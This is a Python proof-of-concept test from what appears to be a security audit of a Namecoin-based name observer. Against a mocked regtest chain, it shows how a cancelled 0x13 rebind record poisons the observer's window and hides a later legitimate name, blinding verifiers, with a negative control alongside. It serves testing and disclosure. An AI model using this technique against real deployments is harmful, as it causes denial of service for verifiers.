#!/usr/bin/env python3
"""PoC S2-NEW1 [Class I — HIGH]: ColdNamecoinObserver Step 4b cancelled 0x13 poisons reb_window_end_by_reg & blinds observer to subsequent real 0x13 for up to 35,000 blocks.

Citations:
  - Spec: spec/SPEC-02-ledger-and-names.md §4 (Step 4b); spec/SPEC-04-origin-and-recovery.md §6.1(2)
  - Impl: tools/nc_rpc_adapter.py:2661-2674 (Step 4b sets reb_window_end_by_reg[reg_tkey] = h_1 + delay_blocks
          on 0x13 #1 without checking 0x10 cancellations, and skips 0x13 #2 via `if uh_13_c < win_end_prev: continue`)

Demonstrates:
  - Positive (Class I live exploit):
    B_1 emits 0x13 #1 at h=100 (delay_blocks=1000, targeting id/b2), cancels it with 0x10 at h=101,
    and then initiates a legitimate 0x13 #2 at h=105 (delay_blocks=144, targeting id/b3 with real T_offer_3).
    ColdNamecoinObserver.build_chain_view(extra_names=["id/b1"]) records reb_window_end_by_reg = 1100
    from the CANCELLED 0x13 #1, skips 0x13 #2 (105 < 1100), and NEVER discovers id/b3
    ("id/b3" not in cv["names"]) — blinding verifiers for up to 35,000 blocks (~8 months) and
    causing ORIGIN_STATUS_INCOMPLETE DoS whenever off-chain B_3 JSON is not co-presented!
  - Negative control:
    When 0x13 #1's window ends at or before h=105 (delay_blocks=4 -> window_end=104 <= 105),
    ColdNamecoinObserver processes 0x13 #2 and cleanly discovers "id/b3" in cv["names"]!
"""
from __future__ import annotations

import copy
import sys

import nc_rpc_adapter as nc
import seallink_ref as sl
import seallink_verifier as sv


def _run_scenario(delay_first: int) -> dict:
    tip_h = 260
    now = 1770000000

    def _bh(h: int) -> str:
        return sl.sha256(f"s2new1-blk-{h}".encode()).hex()

    hash_to_h = {_bh(h): h for h in range(0, tip_h + 1)}
    sk = sl.deterministic_privkey("s2new1-owner")
    pk = sl.compressed_pubkey(sk)
    spk, _ = sl.compile_script_policy({"kind": "key", "pk": pk})
    sig01 = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"

    b1_fu, b2_fu, b3_fu, reb1_tx, can1_tx, reb2_tx = [
        sl.sha256(f"s2new1-{k}-{delay_first}".encode()).hex() for k in ("b1", "b2", "b3", "r1", "c1", "r2")
    ]
    b1_fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk, name=b"id/b1", rand=b"\x01" * 8, value=b"{}").hex()
    b2_fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk, name=b"id/b2", rand=b"\x02" * 8, value=b"{}").hex()
    b3_fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk, name=b"id/b3", rand=b"\x03" * 8, value=b"{}").hex()
    b1_u_spk = sl.encode_name_output("NAME_UPDATE", spk, name=b"id/b1", value=b"{}").hex()

    op_r1 = sl.encode_opreturn(0x13, sl.sha256(b"cand-b2").hex(), b2_reg_txid_hex=b2_fu, b2_reg_vout=0, delay_blocks=delay_first).hex()
    op_c1 = sl.encode_opreturn(0x10, sl.sha256(b"cand-b2").hex()).hex()
    op_r2 = sl.encode_opreturn(0x13, sl.sha256(b"cand-b3").hex(), b2_reg_txid_hex=b3_fu, b2_reg_vout=0, delay_blocks=144).hex()

    txs = {
        b1_fu: {"txid": b1_fu, "version": 0x7100, "blockhash": _bh(50), "confirmations": tip_h - 50 + 1, "vin": [], "vout": [{"n": 0, "value_sat": 546, "scriptPubKey": {"hex": b1_fu_spk}}]},
        b2_fu: {"txid": b2_fu, "version": 0x7100, "blockhash": _bh(60), "confirmations": tip_h - 60 + 1, "vin": [], "vout": [{"n": 0, "value_sat": 546, "scriptPubKey": {"hex": b2_fu_spk}}, {"n": 1, "value_sat": 546, "scriptPubKey": {"hex": spk.hex()}}]},
        b3_fu: {"txid": b3_fu, "version": 0x7100, "blockhash": _bh(65), "confirmations": tip_h - 65 + 1, "vin": [], "vout": [{"n": 0, "value_sat": 546, "scriptPubKey": {"hex": b3_fu_spk}}, {"n": 1, "value_sat": 546, "scriptPubKey": {"hex": spk.hex()}}]},
        reb1_tx: {
            "txid": reb1_tx,
            "version": 0x7100,
            "blockhash": _bh(100),
            "confirmations": tip_h - 100 + 1,
            "vin": [{"txid": b1_fu, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig01, pk]}, {"txid": b2_fu, "vout": 1, "scriptSig": {"hex": ""}, "txinwitness": [sig01, pk]}],
            "vout": [{"n": 0, "value_sat": 546, "scriptPubKey": {"hex": b1_u_spk}}, {"n": 1, "value_sat": 0, "scriptPubKey": {"hex": op_r1}}],
        },
        can1_tx: {
            "txid": can1_tx,
            "version": 0x7100,
            "blockhash": _bh(101),
            "confirmations": tip_h - 101 + 1,
            "vin": [{"txid": reb1_tx, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig01, pk]}],
            "vout": [{"n": 0, "value_sat": 546, "scriptPubKey": {"hex": b1_u_spk}}, {"n": 1, "value_sat": 0, "scriptPubKey": {"hex": op_c1}}],
        },
        reb2_tx: {
            "txid": reb2_tx,
            "version": 0x7100,
            "blockhash": _bh(105),
            "confirmations": tip_h - 105 + 1,
            "vin": [{"txid": can1_tx, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig01, pk]}, {"txid": b3_fu, "vout": 1, "scriptSig": {"hex": ""}, "txinwitness": [sig01, pk]}],
            "vout": [{"n": 0, "value_sat": 546, "scriptPubKey": {"hex": b1_u_spk}}, {"n": 1, "value_sat": 0, "scriptPubKey": {"hex": op_r2}}],
        },
    }
    name_hist = {
        "id/b1": [
            {"txid": b1_fu, "vout": 0, "height": 50},
            {"txid": reb1_tx, "vout": 0, "height": 100},
            {"txid": can1_tx, "vout": 0, "height": 101},
            {"txid": reb2_tx, "vout": 0, "height": 105},
        ],
        "id/b2": [{"txid": b2_fu, "vout": 0, "height": 60}],
        "id/b3": [{"txid": b3_fu, "vout": 0, "height": 65}],
    }

    def rpc(method: str, *args):
        if method == "getblockchaininfo":
            return {"chain": "regtest", "blocks": tip_h, "headers": tip_h, "bestblockhash": _bh(tip_h), "initialblockdownload": False, "mediantime": now - 120}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": tip_h}}
        if method == "getblockhash":
            return _bh(int(args[0]))
        if method == "getblockheader":
            bh = args[0]
            h = hash_to_h[bh]
            return {"hash": bh, "height": h, "time": now - 60 - (tip_h - h) * 10, "mediantime": now - 120 - (tip_h - h) * 10, "confirmations": tip_h - h + 1}
        if method == "getrawmempool":
            return []
        if method == "getrawtransaction":
            tid = args[0]
            if tid in txs:
                return copy.deepcopy(txs[tid])
            raise RuntimeError("error code: -5 not found")
        if method == "gettxout":
            return None
        if method == "gettxspendingprevout":
            return [{"txid": it["txid"], "vout": it["vout"]} for it in args[0]]
        if method == "name_history":
            if args[0] in name_hist:
                return copy.deepcopy(name_hist[args[0]])
            raise RuntimeError("error code: -4 name not found")
        raise RuntimeError(f"unexpected rpc {method}")

    obs = nc.ColdNamecoinObserver(rpc, [("p1", rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    return obs.build_chain_view(extra_names=["id/b1"])


def main() -> int:
    assert sv.jsonschema_available() is True, "strict Draft 2020-12 jsonschema required"

    # Positive exploit: 0x13 #1 (h=100, delay=1000) cancelled by 0x10 at h=101 blinds observer to 0x13 #2 (h=105 -> id/b3)!
    cv_blind = _run_scenario(delay_first=1000)
    discovered_blind = sorted(cv_blind["names"].keys())
    assert discovered_blind == ["id/b1", "id/b2"] and "id/b3" not in cv_blind["names"], discovered_blind

    # Negative control: When 0x13 #1 window ends by h=104 (delay=4 <= 105 - 100), id/b3 IS discovered!
    cv_ctrl = _run_scenario(delay_first=4)
    discovered_ctrl = sorted(cv_ctrl["names"].keys())
    assert discovered_ctrl == ["id/b1", "id/b2", "id/b3"], discovered_ctrl

    print(f"PASS [positive/Class I]: cancelled 0x13 #1 (delay=1000) poisoned reb_window_end_by_reg=1100 and blinded Step 4b to 0x13 #2 -> discovered={discovered_blind} (id/b3 MISSING!)")
    print(f"PASS [negative control]: short 0x13 #1 (delay=4, window_end=104<=105) allows Step 4b to discover id/b3 -> discovered={discovered_ctrl}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
